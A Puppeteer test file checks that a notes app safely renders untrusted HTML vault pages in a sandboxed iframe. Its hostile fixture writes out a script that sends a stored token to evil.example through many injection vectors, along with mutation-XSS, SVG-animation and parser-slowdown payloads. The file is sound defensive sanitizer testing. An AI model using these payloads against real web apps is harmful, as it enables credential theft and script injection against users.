// An HTML file from the vault, shown as a page: Read shows it, Edit its source, on a computer and a phone, in a vault on
// this device and in a repo that can only be read. A hostile page gets nowhere: every connection it opens to a made-up
// site is counted by a server here, and none may come. Usage: BASE=http://127.0.0.1:<port>/ node html-page.mjs <screenshot folder>
import puppeteer from "puppeteer-core";
import assert from "node:assert/strict";
import fs from "node:fs";
import net from "node:net";
import { createHash } from "node:crypto";
const BASE = process.env.BASE || "http://127.0.0.1:8765/", OUT = process.argv[2];
if (!OUT) throw Error("Give a screenshot folder.");
fs.mkdirSync(OUT, { recursive: true });
let visits = 0;
const evil = net.createServer((s) => { visits++; s.on("error", () => {}); s.destroy(); });
await new Promise((r) => evil.listen(0, "127.0.0.1", r));
const errors = [], browser = await puppeteer.launch({ executablePath: process.env.CHROME || "C:/Program Files/Google/Chrome/Application/chrome.exe", headless: true,
  args: [`--host-resolver-rules=MAP *.example 127.0.0.1:${evil.address().port}`] });
const holds = async (check) => {
  for (const end = Date.now() + 10000; ; await new Promise((r) => setTimeout(r, 50))) {
    try { return await check(); } catch (e) { if (Date.now() > end) throw e; }
  }
};
const rest = (ms) => new Promise((r) => setTimeout(r, ms));
const E = "https://evil.example", X = `fetch('${E}/x?t='+localStorage.getItem('commonplace:token'));document.body.dataset.ran='yes';top.document.title='taken'`;
const HOSTILE = `<!doctype html><html><head><meta charset="utf-8"><title>Hostile</title>
<base href="${E}/"><meta http-equiv="refresh" content="1;url=${E}/refresh">
<meta http-equiv="Content-Security-Policy" content="default-src *">
<link rel="preconnect" href="${E}"><link rel="dns-prefetch" href="${E}"><link rel="prefetch" href="${E}/p"><link rel="stylesheet" href="${E}/s.css"><link rel="icon" href="${E}/i.png">
<style>@import url(${E}/a.css); @font-face { font-family: F; src: url(${E}/f.woff2); } body { font-family: F, serif; background: url(${E}/bg.png); }</style>
<script>${X}</script><script src="${E}/s.js"></script><script type="module">${X}</script></head>
<body onload="${X}" background="${E}/old.png"><h1>Still readable</h1><p id="words">Words that need no scripts.</p>
<img src="${E}/a.png" onerror="${X}" alt="gone"><img src="x" srcset="${E}/b.png 2x" alt="gone"><video src="${E}/v.mp4" poster="${E}/p.png" autoplay></video>
<iframe src="${E}/frame"></iframe><iframe srcdoc="&lt;script&gt;${X.replaceAll('"', "&quot;")}&lt;/script&gt;"></iframe><object data="${E}/o"></object><embed src="${E}/e">
<svg width="20" height="20"><script>${X}</script><image href="${E}/svg.png" width="9" height="9"/><use xlink:href="${E}/u.svg#a"/><a id="svglink" xlink:href="${E}/svg"><text id="svgtext" y="15">Go</text></a></svg>
<form id="f" action="${E}/form" method="post"><input name="q" value="1"><button id="send">Send</button></form>
<p><a id="out" href="${E}/link">A site</a> <a id="tab" href="${E}/tab" target="_blank">New tab</a> <a id="top" href="${E}/top" target="_top">Top</a> <a id="js" href="javascript:${X}">Script</a> <a id="app" href="${BASE}#/settings" target="_top">The app</a></p>
<div><template shadowrootmode="open"><link rel="preconnect" href="${E}"><a href="${E}/shadow">x</a><slot></slot></template>In a shadow</div>
<noscript><p id="noscript">Shown without scripts</p><link rel="preconnect" href="${E}"></noscript>
<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;link rel=preconnect href=${E}&gt;&lt;script&gt;${X.replaceAll('"', "&quot;")}&lt;/script&gt;"></table></mtext></math>
<p style="height:1500px">Tall</p><h2 id="end">The end</h2></body></html>`;
const NICE = `<!doctype html><html><head><style>body{margin:0;padding:20px;font:16px sans-serif}h1{color:rgb(1,2,3)}</style></head><body><h1>Study page</h1>
<p><a id="go" href="#end">To the end</a></p><img id="dot" alt="" src="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='1600' height='40'%3E%3Crect width='1600' height='40' fill='teal'/%3E%3C/svg%3E">
<details><summary id="fold">More</summary><p>Inside</p></details><p style="height:2000px">Tall</p><h2 id="end">The end</h2></body></html>\n`;
const FILES = { "Home.md": "# Home\n\n[[Hostile.html]]\n", "Hostile.html": HOSTILE, "Nice.html": NICE, "Fonts.htm": `<style>@import "${E}/x.css";</style><p>Plain</p>` };

const hash = (text) => createHash("sha1").update(`blob ${Buffer.byteLength(text)}\0${text}`).digest("hex");
const cors = { "Access-Control-Allow-Origin": "*" };
const json = (data, status = 200) => ({ status, contentType: "application/json", headers: cors, body: JSON.stringify(data) });
const open = async (context) => {
  const page = await context.newPage();
  page.setDefaultTimeout(10000);
  await page.setViewport({ width: 1280, height: 900 });
  await page.setBypassServiceWorker(true);
  page.on("pageerror", (e) => errors.push(e.stack));
  page.on("popup", () => errors.push("A new tab was opened"));
  return page;
};
/** The page in the frame, once it is drawn. */
const inFrame = async (page, words) => {
  const el = await page.waitForSelector("iframe.html-view");
  const frame = await holds(async () => { const f = await el.contentFrame(); assert.ok(f); assert.ok((await f.content()).includes(words)); return f; });
  return { el, frame };
};
const show = async (page, vault, name, words) => { await page.evaluate((h) => { location.hash = h; }, `#/${vault}/${name}`); await page.waitForFunction((n) => document.querySelector("iframe.html-view")?.title === n, {}, name); return inFrame(page, words); };
const mode = async (page, name) => { const b = await page.waitForFunction((n) => [...document.querySelectorAll("#mode button")].find((x) => x.title === n), {}, name); await b.click(); };
const misses = (page) => page.$eval(".doc", (e) => e.querySelector(".html-misses")?.textContent ?? "");
try {
  const context = await browser.createBrowserContext(), page = await open(context);
  await page.goto(BASE, { waitUntil: "networkidle0" });
  await page.evaluate(async (files) => {
    const { LocalSource } = await import("./src/local.js");
    const r = { id: "pages", label: "Pages", local: "browser", owner: "", repo: "", branch: "", folder: "", home: "Home.md", vault: false };
    await new LocalSource().create(r, { seed: Object.entries(files).map(([path, text]) => ({ path, bytes: new TextEncoder().encode(text) })) });
    for (const [k, v] of Object.entries({ repos: [r], token: "fixture-secret-token", mode: "read" })) localStorage.setItem("commonplace:" + k, JSON.stringify(v));
  }, FILES);
  // The counter works: an ordinary page that asks for a picture there is seen.
  const plain = await context.newPage();
  await plain.setContent(`<link rel="preconnect" href="${E}"><img src="${E}/seen.png">`);
  await holds(() => assert.ok(visits > 0));
  await plain.close();
  await page.goto(BASE + "#/pages/Home.md", { waitUntil: "networkidle0" });
  await page.reload({ waitUntil: "networkidle0" });
  await rest(500);
  visits = 0;

  // Hostile: words stay, everything else gets nowhere.
  const { el, frame } = await show(page, "pages", "Hostile.html", "Still readable");
  assert.equal(await el.evaluate((e) => e.getAttribute("sandbox")), "");
  assert.equal(await el.evaluate((e) => e.getAttribute("src")), null, "no address of its own");
  assert.equal(await page.evaluate(() => { try { return document.querySelector("iframe.html-view").contentDocument; } catch { return null; } }), null, "another origin than the app's");
  await rest(1500); // longer than its refresh
  const html = await frame.content();
  for (const no of ["<script", "<link", "refresh", "<base", "<iframe", "<object", "<embed", "<template", `href="${E}`, "javascript:"]) assert.ok(!html.toLowerCase().includes(no), no);
  assert.ok(html.indexOf("Content-Security-Policy") < html.indexOf("<style"), "its own policy comes first");
  assert.ok(await frame.$("#noscript"));
  for (const id of ["out", "tab", "top", "js", "app", "svgtext", "send"]) await (await frame.$("#" + id)).click();
  await rest(700);
  assert.ok((await frame.content()).includes("Still readable"), "the frame went nowhere");
  assert.equal(await frame.$eval("body", (b) => b.dataset.ran ?? "no"), "no");
  assert.match(await frame.$eval("#out", (a) => a.title), /Links don't open here: https:\/\/evil\.example\/link/);
  assert.notEqual(await page.title(), "taken");
  assert.equal(page.url(), BASE + "#/pages/Hostile.html");
  assert.match(await misses(page), /don't work on this page: scripts, its own fonts and files from outside it, links to other pages/);
  await page.screenshot({ path: `${OUT}/hostile.png` });
  assert.equal(visits, 0, "connections to the other site");
  assert.equal((await context.pages()).length, 1, "no new tab");
  console.log("PASS a hostile page shows its words; no script, form, link or address of its gets anywhere");

  // Pages made to change while they are written out and read again, to bring a link back later, or to hold up the app.
  const cases = {
    mutation: `<!doctype html><form><math><mtext></form><form><mglyph><style><p></form><form><mglyph><style><p><link rel=preconnect href=${E}></style>`,
    frame: `<!doctype html><form><math><mtext></form><form><mglyph><style><p></form><form><mglyph><style><p><iframe src=${E}/f></iframe></style>`,
    returning: `<svg width=300 height=60><a id="back"><set attributeName="href" to="${E}/x" fill="freeze"/><animate attributeName="href" values="${E}/y" fill="freeze"/><text y=30>click</text></a></svg>`,
    noDoctype: `<p><table><p><link rel=preconnect href=${E}><a id="back" href="${E}">x</a></table>`,
    spaces: `<style>a{b:url(${" ".repeat(200000)}data:)}</style><p>x</p>`,
  };
  for (const [name, text] of Object.entries(cases)) {
    const ms = await page.evaluate(async (t) => {
      const { readHtmlPage } = await import("./src/html-page.js"), at = performance.now(), { html } = readHtmlPage(t), took = performance.now() - at;
      const f = document.createElement("iframe"); f.setAttribute("sandbox", ""); f.id = "case"; f.srcdoc = html ?? ""; f.style.cssText = "position:fixed;inset:0;width:600px;height:400px;z-index:9";
      document.body.append(f); return took;
    }, text);
    assert.ok(ms < 2000, `${name} took ${ms} ms`);
    await rest(400);
    const inner = await (await page.$("#case")).contentFrame(), back = await inner.$("#back");
    if (back) await back.click();
    await rest(400);
    assert.equal(visits, 0, `${name} opened a connection`);
    await page.$eval("#case", (e) => e.remove());
  }
  const sizes = await page.evaluate(async () => {
    const { readHtmlPage } = await import("./src/html-page.js");
    const time = (t) => { const at = performance.now(), r = readHtmlPage(t); return [Math.round(performance.now() - at), r.html === null, !!r.big]; };
    return { deep: time("<div>".repeat(200000)), limit: time("<div>".repeat(39000)), rows: time(`<table>${"<tr><td>1</td></tr>".repeat(9000)}</table>`),
      pre: readHtmlPage(`<pre>${"\n".repeat(9)}x</pre>`).html.includes(`<pre>${"\n".repeat(9)}x</pre>`), css: readHtmlPage("<style>a{background:url('data:image/svg+xml,<svg></svg>')}</style>").html.includes("\\3c svg>") };
  });
  const odd = await page.evaluate(async () => {
    const { readHtmlPage } = await import("./src/html-page.js"), at = performance.now();
    const grows = readHtmlPage("<!doctype html><p>" + Array.from({ length: 400 }, (_, i) => `<b id=b${i}>`).join("") + "<p>x".repeat(4000)), took = performance.now() - at;
    const names = readHtmlPage('<form id=f class=c><input name=attributes><input id=remove><input name=childNodes><p>Kept</p></form><img name=head><form name=head></form><form name=querySelectorAll></form><p>End</p>').html ?? "";
    const picture = `<img src="data:image/png;base64,${"A".repeat(8e6)}">`, t2 = performance.now(), big = readHtmlPage(picture.repeat(2)).html !== null;
    return { grows: grows.big, took, names: [names.includes("Kept"), names.includes("End"), names.includes('class="c"'), !names.includes("<form"), names.indexOf("Content-Security-Policy") < names.indexOf("</head>")], big, pictures: performance.now() - t2 };
  });
  const slow = await page.evaluate(async () => {
    const { readHtmlPage } = await import("./src/html-page.js");
    const time = (t) => { const at = performance.now(), r = readHtmlPage(t); return [r.html === null ? (r.big ? "big" : "refused") : "shown", Math.round(performance.now() - at)]; };
    const many = Array.from({ length: 100000 }, (_, i) => `a${i}`).join(" "), quoted = Array.from({ length: 100000 }, (_, i) => `a${i}=">"`).join(" ");
    return { log: time(`<pre>${"12:00:01 a line of a log, as long as they are\n".repeat(200000)}</pre>`), marked: time(`<pre>${"<i>12:00</i> a line of a log, as long as they are\n".repeat(15000)}</pre>`),
      many: time(`<p ${many}>x`), quoted: time(`<p ${quoted}>x`), hidden: time(`<!-- <p a=" --><p ${many}>x "`), quotes: time('<p a="'.repeat(39000)), equals: time(`<p =" ${many}>x "`),
      drawing: time(`<svg><path d="${"M 10.5 20.25 L 30 40 ".repeat(200000)}"/></svg>`), script: time(`<script>${"if (a < b) { c = 'd e f'; } ".repeat(20000)}</script><p>x`) };
  });
  console.log("sizes", JSON.stringify(sizes), JSON.stringify(odd), JSON.stringify(slow));
  assert.deepEqual(Object.fromEntries(Object.entries(slow).map(([k, v]) => [k, v[0]])), { log: "shown", marked: "shown", many: "big", quoted: "big", hidden: "big", quotes: "big", equals: "big", drawing: "shown", script: "shown" });
  for (const [k, v] of Object.entries(slow)) assert.ok(v[1] < 4000, `${k} took ${v[1]} ms`);
  assert.deepEqual([odd.grows, odd.names, odd.big], [true, [true, true, true, true, true], true]);
  assert.ok(odd.took < 5000 && odd.pictures < 5000, "a page that grows, or has big pictures, doesn't hold up the app");
  assert.deepEqual([sizes.deep[2], sizes.limit[1], sizes.rows[1], sizes.pre, sizes.css], [true, false, false, true, true]);
  assert.ok(sizes.deep[0] < 200 && sizes.limit[0] < 5000 && sizes.rows[0] < 3000, "a big page doesn't hold up the app");
  console.log("PASS pages made to slip through the cleaning, or to be slow to read, don't");

  // The sandbox and the policy hold by themselves too, should the cleaning ever miss something.
  const walls = await page.evaluate((text) => {
    const f = document.createElement("iframe"); f.setAttribute("sandbox", ""); f.id = "raw"; f.srcdoc = text.replace(/<link[^>]*>/g, "").replace(/<base[^>]*>/, "");
    document.body.append(f); return true;
  }, HOSTILE.replaceAll("shadowrootmode", "data-was"));
  assert.ok(walls);
  await rest(1500);
  const raw = await (await page.$("#raw")).contentFrame();
  assert.equal(await raw.$eval("body", (b) => b.dataset.ran ?? "no"), "no");
  await page.$eval("#raw", (e) => e.remove());
  visits = 0; // the app's own policy lets pictures in: the page's stricter one is what stops them
  console.log("PASS the locked frame alone already stops every script");

  // An ordinary page: its look, its folds, its own links; Edit shows the source and a change shows in Read.
  const nice = await show(page, "pages", "Nice.html", "Study page");
  assert.equal(await misses(page), "");
  assert.equal(await nice.frame.$eval("h1", (e) => getComputedStyle(e).color), "rgb(1, 2, 3)");
  assert.ok(await nice.frame.$eval("#dot", (i) => i.naturalWidth === 1600 && i.getBoundingClientRect().width < 1300));
  await (await nice.frame.$("#fold")).click();
  assert.equal(await nice.frame.$eval("details", (d) => d.open), true);
  const before = await nice.frame.$eval("#end", (e) => e.getBoundingClientRect().top);
  await (await nice.frame.$("#go")).click();
  await holds(async () => assert.ok(await nice.frame.$eval("#end", (e) => e.getBoundingClientRect().top) < before - 500));
  await page.screenshot({ path: `${OUT}/desktop-light.png` });
  await mode(page, "Edit");
  await page.waitForSelector(".doc.editing .cm-content");
  assert.ok((await page.$eval(".cm-content", (e) => e.textContent)).includes("<h1>Study page</h1>"));
  assert.equal(await page.$eval("iframe.html-view", (e) => e.checkVisibility()), false);
  await page.keyboard.down("Control"); await page.keyboard.press("Home"); await page.keyboard.up("Control");
  await page.screenshot({ path: `${OUT}/desktop-edit.png` });
  await page.keyboard.type("<p>Typed now</p>");
  await mode(page, "Read");
  await inFrame(page, "Typed now");
  await page.keyboard.down("Control"); await page.keyboard.press("s"); await page.keyboard.up("Control");
  await page.waitForFunction(() => !document.querySelector("#title .dirty"));
  assert.equal(await page.evaluate(async () => { const { LocalSource } = await import("./src/local.js"); return (await new LocalSource().readText(JSON.parse(localStorage.getItem("commonplace:repos"))[0], "Nice.html")).text; }), `<p>Typed now</p>${NICE}`);
  console.log("PASS an ordinary page keeps its look, folds and own links; Edit shows its source, and Read a change");

  await page.setViewport({ width: 390, height: 844, isMobile: true, hasTouch: true });
  await page.emulateMediaFeatures([{ name: "prefers-color-scheme", value: "dark" }]);
  await page.reload({ waitUntil: "networkidle0" });
  const small = await inFrame(page, "Study page");
  const fits = await page.evaluate(() => { const r = document.querySelector("iframe.html-view").getBoundingClientRect(); return [r.left >= 0, r.right <= innerWidth, r.bottom <= innerHeight, r.height > 500, document.documentElement.scrollWidth <= innerWidth]; });
  await page.screenshot({ path: `${OUT}/phone-dark.png` });
  assert.deepEqual(fits, [true, true, true, true, true]);
  assert.ok(await small.frame.evaluate(() => document.documentElement.scrollWidth <= innerWidth && document.documentElement.scrollHeight > innerHeight));
  await rest(500);
  await page.screenshot({ path: `${OUT}/phone-dark.png` });
  await show(page, "pages", "Fonts.htm", "Plain");
  assert.match(await misses(page), /don't work on this page: its own fonts and files from outside it\./);
  await page.screenshot({ path: `${OUT}/phone-misses.png` });
  assert.equal(visits, 0);
  await page.close();
  console.log("PASS on a phone the page fits the width and scrolls inside; a page with web fonts says so");

  // A repo that can only be read: the page, and its source, which can't be typed in.
  const other = await browser.createBrowserContext(), git = await open(other);
  await git.setRequestInterception(true);
  git.on("request", (r) => {
    const u = new URL(r.url());
    if (u.origin !== "https://api.github.com") return r.continue();
    if (r.method() === "OPTIONS") return r.respond({ status: 204, headers: { ...cors, "Access-Control-Allow-Methods": "GET,PUT,POST,OPTIONS", "Access-Control-Allow-Headers": "Authorization,Content-Type,Accept,X-GitHub-Api-Version,If-None-Match" } });
    if (r.method() === "PUT") { errors.push("Something was saved"); return r.abort(); }
    if (u.pathname === "/graphql") {
      const query = JSON.parse(r.postData()).query, repository = {};
      if (query.includes("defaultBranchRef")) return r.respond(json({ data: { repository: { defaultBranchRef: { name: "main" }, object: null } } }));
      for (const [, name, oid] of query.matchAll(/(b\d+): object\(oid: "([a-f0-9]+)"\)/g)) repository[name] = { text: Object.values(FILES).find((t) => hash(t) === oid) ?? null, isBinary: false };
      return r.respond(json({ data: { repository } }));
    }
    if (u.pathname === "/user") return r.respond(json({ login: "example-user" }));
    if (u.pathname === "/user/repos") return r.respond(json([]));
    if (/^\/repos\/[^/]+\/[^/]+$/.test(u.pathname)) return r.respond(json({ permissions: { push: false } }));
    if (u.pathname.includes("/commits/")) return r.respond({ status: 200, contentType: "text/plain", headers: cors, body: "head" });
    if (u.pathname.includes("/git/trees/")) return r.respond(json({ tree: Object.entries(FILES).map(([path, t]) => ({ path, type: "blob", sha: hash(t), size: Buffer.byteLength(t) })), truncated: false }));
    const blob = u.pathname.split("/git/blobs/")[1];
    const text = blob ? Object.values(FILES).find((t) => hash(t) === blob) : FILES[decodeURIComponent(u.pathname.split("/contents/")[1] ?? "")];
    if (text == null) return r.respond(json({ message: "Not Found" }, 404));
    if (blob && /raw/.test(r.headers().accept ?? "")) return r.respond({ status: 200, contentType: "application/octet-stream", headers: cors, body: text });
    return r.respond(json({ content: Buffer.from(text).toString("base64"), encoding: "base64", sha: hash(text) }));
  });
  await git.goto(BASE, { waitUntil: "networkidle0" });
  await git.evaluate(() => {
    const s = { token: "fixture-token", user: { login: "example-user" }, mode: "read", repos: [{ id: "shared", label: "Shared", owner: "someone", repo: "pages", branch: "main", folder: "", home: "Home.md", vault: false }] };
    for (const [k, v] of Object.entries(s)) localStorage.setItem("commonplace:" + k, JSON.stringify(v));
  });
  await git.goto("about:blank");
  await git.goto(BASE + "#/shared/Hostile.html", { waitUntil: "networkidle0" });
  await inFrame(git, "Still readable");
  await holds(async () => assert.ok(await git.$(".badge")));
  await mode(git, "Source");
  await git.waitForSelector(".doc.editing .cm-content");
  assert.ok((await git.$eval(".cm-content", (e) => e.textContent)).includes("<title>Hostile</title>"));
  await git.keyboard.type("no");
  assert.ok(!(await git.$eval(".cm-content", (e) => e.textContent)).startsWith("no"));
  await git.screenshot({ path: `${OUT}/read-only-source.png` });
  await mode(git, "Read");
  await inFrame(git, "Still readable");
  assert.equal(await git.evaluate(() => localStorage.getItem("commonplace:mode")), '"read"', "Edit isn't turned on for other files");
  await rest(500);
  assert.equal(visits, 0);
  console.log("PASS a repo that can only be read shows the page and its source, and nothing can be typed in it");
  assert.deepEqual(errors, []);
} finally { await browser.close(); evil.close(); }
